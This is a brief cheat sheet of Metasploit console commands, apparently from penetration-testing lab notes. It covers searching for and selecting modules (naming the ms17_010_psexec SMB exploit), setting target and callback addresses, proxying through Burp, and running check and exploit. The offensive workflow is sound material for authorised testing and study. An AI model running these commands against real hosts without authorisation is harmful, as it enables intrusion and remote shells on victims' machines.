---
description: Search, configure and run Metasploit modules.
icon: bug
---

# Metasploit

## msfconsole

{% tabs %}
{% tab title="Search & Select" %}
| Command | Description |
| --- | --- |
| `msfconsole` | Start the console |
| `search <NAME>` | Search modules, e.g. `search eternalblue` |
| `use <MODULE_PATH>` | Select a module, e.g. `use exploit/windows/smb/ms17_010_psexec` |
{% endtab %}

{% tab title="Configure" %}
| Command | Description |
| --- | --- |
| `show options` | List the module options |
| `set RHOSTS <TARGET>` | Target host |
| `set RPORT <PORT>` | Target port |
| `set LHOST tun0` | Local address, here the VPN interface |
| `set PROXIES HTTP:127.0.0.1:8080` | Send the module traffic through Burp |
{% endtab %}

{% tab title="Run" %}
| Command | Description |
| --- | --- |
| `check` | Check whether the target is vulnerable |
| `run` or `exploit` | Run the module |
{% endtab %}
{% endtabs %}

## Notes

* Run `check` before `run` when the module supports it, to avoid crashing a service that is not vulnerable.
* `auxiliary/scanner/...` modules are useful beyond exploitation.
* `LHOST` and `LPORT` must be reachable from the target: on a VPN lab that is `tun0`.
